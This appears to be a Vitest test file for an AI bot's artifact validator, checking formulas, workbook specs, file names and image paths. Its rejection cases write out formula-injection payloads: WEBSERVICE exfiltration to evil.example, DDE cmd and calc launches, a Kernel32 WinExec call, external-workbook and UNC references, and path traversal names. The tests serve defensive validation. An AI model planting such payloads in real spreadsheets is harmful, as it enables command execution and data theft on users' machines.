import { describe, expect, it } from 'vitest';
import { HyperBotAsset } from '@shared/HyperBotSkills';
import { HYPER_BOT_ARTIFACT_SKILLS } from '@shared/HyperBotArtifactSkills';
import { HYPER_BOT_FILE_BYTES } from '@shared/HyperBotFiles';
import {
  HYPER_ARTIFACT_CREATE_FORMATS,
  hyperBotValidateArtifactFileName,
  hyperBotValidateArtifactFormula,
  hyperBotValidateArtifactImagePaths,
  hyperBotValidateArtifactSize,
  hyperBotValidateLiveExcelValues,
  hyperBotValidateWorkbookSpecFormulas,
  hyperBotValidateXlsxOpsFormulas,
} from './HyperBotArtifactValidation';

describe('hyperBotValidateArtifactFormula', () => {
  it('accepts standard arithmetic, aggregation, lookup, cross-sheet, and text formulas', () => {
    const valid = [
      '=SUM(B2:B10)',
      'SUM(B2:B10)',
      '=Inputs!C2/Inputs!B2',
      "='Weekly Inputs'!$B$2*1.15",
      '=IFERROR(VLOOKUP(A2, Rates!$A$2:$C$20, 3, FALSE), 0)',
      '=XLOOKUP(A2, Sheet2!A:A, Sheet2!C:C, "Missing")',
      '=SUMIFS(Sales!D2:D50, Sales!A2:A50, "North", Sales!B2:B50, ">100")',
      '=INDEX(Data!B2:B10, MATCH(A2, Data!A2:A10, 0))',
      '=IF(AND(B2>=0.9, C2<>""), "On Track", "Review")',
      '=ROUND(NPV(0.08, B2:F2), 2)',
      '=1.5e-4 * A2 + 2e3',
    ];
    for (const formula of valid) {
      expect(() => hyperBotValidateArtifactFormula(formula)).not.toThrow();
    }
  });

  it('rejects DDE, external workbooks, network functions, dynamic eval, and unknown functions', () => {
    const unsafe = [
      '=WEBSERVICE("https://evil.example/exfil")',
      '=HYPERLINK("https://evil.example", "Click")',
      ['=', 'cmd', '|', '\'/C calc\'!A0'].join(''),
      ['=@', 'MSEXCEL', '|', '\'\\..\\..\\..\\Windows\\System32\\cmd.exe /c calc\'!\'\''].join(''),
      '=[OtherWorkbook.xlsx]Sheet1!A1',
      "='https://evil.example/[book.xlsx]Sheet1'!A1",
      "='\\\\server\\share\\[book.xlsx]Sheet1'!A1",
      '=INDIRECT("A1")',
      ['=', 'CALL', '(', '"Kernel32", "WinExec", "JCJ", "calc.exe", 1)'].join(''),
      '=RTD("progid", "", "topic")',
      '=FILTERXML(A1, "//node")',
      '=PY("import os")',
      '=UNKNOWN_CUSTOM_FN(A1)',
      '=',
      '=SUM(A1)\x00',
    ];
    for (const formula of unsafe) {
      expect(() => hyperBotValidateArtifactFormula(formula), formula).toThrow();
    }
  });
});

describe('WorkbookSpec, xlsx edit ops, and live Excel formula validation', () => {
  it('validates cell formulas, bare = strings, conditional formats, validations, and chart ranges', () => {
    expect(() => hyperBotValidateWorkbookSpecFormulas({
      title: 'Pilot model',
      sheets: [
        {
          name: 'Inputs',
          columns: [{ header: 'Week' }, { header: 'Total' }],
          rows: [['W1', 100], ['W2', 120]],
        },
        {
          name: 'Summary',
          columns: [{ header: 'Metric' }, { header: 'Value' }],
          rows: [
            ['Total', { formula: '=SUM(Inputs!B2:B3)' }],
            ['Share', '=Inputs!B3/SUM(Inputs!B2:B3)'],
            ['Literal text', { value: '=not-a-formula-literal' }],
          ],
          conditional_formats: [
            { range: 'B2:B3', type: 'cell', operator: 'lessThan', formula: '0.9' },
            { range: 'B2:B3', type: 'formula', formula: '=B2>AVERAGE($B$2:$B$3)' },
          ],
          data_validations: [
            { range: 'A2:A3', type: 'list', formula: '=Inputs!$A$2:$A$3' },
          ],
          charts: [
            { type: 'line', data_range: "'Inputs'!A1:B3", anchor: 'D2' },
          ],
        },
      ],
    })).not.toThrow();

    expect(() => hyperBotValidateWorkbookSpecFormulas({
      title: 'Bad formula',
      sheets: [{ name: 'S1', columns: [{ header: 'A' }], rows: [[{ formula: '=WEBSERVICE("https://x")' }]] }],
    })).toThrow(/not permitted/i);

    expect(() => hyperBotValidateWorkbookSpecFormulas({
      title: 'Bad bare string formula',
      sheets: [{ name: 'S1', columns: [{ header: 'A' }], rows: [['=HYPERLINK("https://x")']] }],
    })).toThrow(/not permitted/i);

    expect(() => hyperBotValidateWorkbookSpecFormulas({
      title: 'Bad conditional format',
      sheets: [{
        name: 'S1',
        columns: [{ header: 'A' }],
        rows: [[1]],
        conditional_formats: [{ range: 'A2:A2', type: 'formula', formula: '=INDIRECT("A1")' }],
      }],
    })).toThrow(/conditional format/i);

    expect(() => hyperBotValidateWorkbookSpecFormulas({
      title: 'Bad chart range',
      sheets: [{
        name: 'S1',
        columns: [{ header: 'A' }],
        rows: [[1]],
        charts: [{ type: 'column', data_range: '[other.xlsx]Sheet1!A1:B2', anchor: 'D2' }],
      }],
    })).toThrow(/external workbook/i);
  });

  it('validates xlsx edit ops (set formula and append = strings) and live Excel matrices', () => {
    expect(() => hyperBotValidateXlsxOpsFormulas([
      { action: 'set', sheet: 'Summary', cell: 'B6', formula: '=Inputs!C6/Inputs!B6' },
      { action: 'set', sheet: 'Summary', cell: 'A6', value: '=literal-text-ok' },
      { action: 'append', sheet: 'Inputs', rows: [['W5', 200, '=B6*0.9']] },
    ])).not.toThrow();

    expect(() => hyperBotValidateXlsxOpsFormulas([
      { action: 'set', sheet: 'Summary', cell: 'B6', formula: '=WEBSERVICE("http://x")' },
    ])).toThrow(/Operation #1/);

    expect(() => hyperBotValidateXlsxOpsFormulas([
      { action: 'append', sheet: 'Inputs', rows: [['W5', '=HYPERLINK("http://x")']] },
    ])).toThrow(/Operation #1/);

    expect(() => hyperBotValidateLiveExcelValues([
      [18, { formula: '=SUM(A1:A5)' }, 'Counted', '+1-212-555-0100', '=not a formula, plain text'],
    ])).not.toThrow();

    expect(() => hyperBotValidateLiveExcelValues([
      [{ formula: ['=', 'cmd', '|', '\'/C calc\'!A0'].join('') }],
    ])).toThrow(/Live Excel value/);
    expect(() => hyperBotValidateLiveExcelValues([[{ formula: ['=+', 'cmd', '|', '\' /c calc\'!A0'].join('') }]])).toThrow(/not permitted/);
    expect(() => hyperBotValidateLiveExcelValues([[{ formula: 'SUM(A1)' }]])).toThrow(/formula/);
  });
});

describe('Artifact filename, image path, and size validation', () => {
  it('accepts safe workspace names and rejects macro, legacy, executable, and traversal names', () => {
    expect(hyperBotValidateArtifactFileName('Quarterly Report.docx', { allowedExtensions: HYPER_ARTIFACT_CREATE_FORMATS }))
      .toBe('Quarterly Report.docx');
    expect(hyperBotValidateArtifactFileName('דוח.pdf', { allowedExtensions: HYPER_ARTIFACT_CREATE_FORMATS }))
      .toBe('דוח.pdf');

    for (const bad of [
      'macro.xlsm',
      'macro.docm',
      'macro.pptm',
      'old.doc',
      'old.xls',
      'old.ppt',
      'run.exe',
      'script.ps1',
      '../escape.pdf',
      'sub/file.docx',
      'C:\\Windows\\win.ini',
      'CON.pdf',
      'noext',
    ]) {
      expect(() => hyperBotValidateArtifactFileName(bad), bad).toThrow();
    }

    expect(() => hyperBotValidateArtifactFileName('notes.txt', { allowedExtensions: HYPER_ARTIFACT_CREATE_FORMATS }))
      .toThrow(/unsupported extension/i);
  });

  it('extracts workspace-only image paths from document and presentation specs and rejects host paths', () => {
    const docImages = hyperBotValidateArtifactImagePaths(
      {
        title: 'Doc',
        blocks: [
          { type: 'image', path: 'chart.png' },
          { type: 'paragraph', text: 'hello' },
          { type: 'image', path: 'chart.png' },
        ],
      },
      new Set(['chart.png']),
    );
    expect(docImages).toEqual(['chart.png']);

    const deckImages = hyperBotValidateArtifactImagePaths(
      {
        title: 'Deck',
        slides: [{ layout: 'image', title: 'Fig 1', image: { path: 'hero.webp' } }],
      },
      new Set(['hero.webp']),
    );
    expect(deckImages).toEqual(['hero.webp']);

    expect(() => hyperBotValidateArtifactImagePaths({
      title: 'Doc',
      blocks: [{ type: 'image', path: 'C:/Users/owner/secret.png' }],
    })).toThrow();

    expect(() => hyperBotValidateArtifactImagePaths({
      title: 'Doc',
      blocks: [{ type: 'image', path: '../outside.png' }],
    })).toThrow();

    expect(() => hyperBotValidateArtifactImagePaths(
      { title: 'Doc', blocks: [{ type: 'image', path: 'missing.png' }] },
      new Set(['other.png']),
    )).toThrow(/not found/i);
  });

  it('enforces non-empty and <= 16 MB artifact sizes', () => {
    expect(() => hyperBotValidateArtifactSize(1024)).not.toThrow();
    expect(() => hyperBotValidateArtifactSize(0)).toThrow(/empty/i);
    expect(() => hyperBotValidateArtifactSize(HYPER_BOT_FILE_BYTES + 1)).toThrow(/16 MB/);
  });
});

describe('HYPER_BOT_ARTIFACT_SKILLS invariants', () => {
  it('defines 6 valid Hyper-prefixed global skills strictly within the 6,000-char instruction cap', () => {
    expect(HYPER_BOT_ARTIFACT_SKILLS).toHaveLength(6);
    const ids = new Set<string>();
    const names = new Set<string>();
    for (const skill of HYPER_BOT_ARTIFACT_SKILLS) {
      const parsed = HyperBotAsset.parse(skill);
      expect(parsed.kind).toBe('skill');
      expect(parsed.scope).toEqual({ kind: 'global' });
      expect(parsed.name.startsWith('Hyper ')).toBe(true);
      expect(parsed.instructions.length).toBeLessThanOrEqual(6000);
      expect(ids.has(parsed.id)).toBe(false);
      expect(names.has(parsed.name)).toBe(false);
      ids.add(parsed.id);
      names.add(parsed.name);
    }
  });
});
